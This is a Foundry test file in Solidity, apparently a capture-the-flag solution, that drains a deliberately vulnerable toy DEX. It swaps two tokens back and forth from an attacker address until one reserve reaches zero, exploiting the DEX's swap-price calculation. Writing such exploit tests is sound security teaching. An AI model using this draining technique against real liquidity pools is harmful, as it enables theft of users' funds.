// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {Dex, SwappableToken} from "../src/Dex.sol";

contract DexTest is Test {
    SwappableToken public swappabletoken1;
    SwappableToken public swappabletoken2;
    Dex public dex;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dex = new Dex();
        swappabletoken1 = new SwappableToken(address(dex), "Swap", "SW", 110);
        vm.label(address(swappabletoken1), "Token 1");
        swappabletoken2 = new SwappableToken(address(dex), "Swap", "SW", 110);
        vm.label(address(swappabletoken2), "Token 2");
        dex.setTokens(address(swappabletoken1), address(swappabletoken2));

        dex.approve(address(dex), 100);
        dex.addLiquidity(address(swappabletoken1), 100);
        dex.addLiquidity(address(swappabletoken2), 100);

        vm.label(attacker, "Attacker");

        // Set up the attacker with some initial balance
        swappabletoken1.transfer(attacker, 10);
        swappabletoken2.transfer(attacker, 10);

        //DO_NOT_TOUCH
    }

    function test_Exploit() public {
        vm.startPrank(attacker);

        swappabletoken1.approve(address(dex), type(uint256).max);
        swappabletoken2.approve(address(dex), type(uint256).max);

        while (swappabletoken1.balanceOf(address(dex)) > 0) {
            uint256 attackerBalance1 = swappabletoken1.balanceOf(attacker);
            if (attackerBalance1 > 0) {
                uint256 maxSwap1 = attackerBalance1;
                uint256 expectedOut1 = dex.getSwapPrice(
                    address(swappabletoken1),
                    address(swappabletoken2),
                    maxSwap1
                );
                // clamp so we don’t try to drain more than the DEX has
                if (expectedOut1 > swappabletoken2.balanceOf(address(dex))) {
                    maxSwap1 =
                        (swappabletoken1.balanceOf(address(dex)) *
                            swappabletoken2.balanceOf(address(dex))) /
                        (swappabletoken2.balanceOf(address(dex)) + 1); // safe upper bound
                }
                dex.swap(
                    address(swappabletoken1),
                    address(swappabletoken2),
                    maxSwap1
                );
            }

            uint256 attackerBalance2 = swappabletoken2.balanceOf(attacker);
            if (
                attackerBalance2 > 0 &&
                swappabletoken1.balanceOf(address(dex)) > 0
            ) {
                uint256 maxSwap2 = attackerBalance2;
                uint256 expectedOut2 = dex.getSwapPrice(
                    address(swappabletoken2),
                    address(swappabletoken1),
                    maxSwap2
                );
                if (expectedOut2 > swappabletoken1.balanceOf(address(dex))) {
                    maxSwap2 =
                        (swappabletoken2.balanceOf(address(dex)) *
                            swappabletoken1.balanceOf(address(dex))) /
                        (swappabletoken1.balanceOf(address(dex)) + 1);
                }
                dex.swap(
                    address(swappabletoken2),
                    address(swappabletoken1),
                    maxSwap2
                );
            }
        }

        vm.stopPrank();

        is_Drained();
    }

    function is_Drained() internal view {
        require(swappabletoken1.balanceOf(address(dex)) == 0);
    }
}
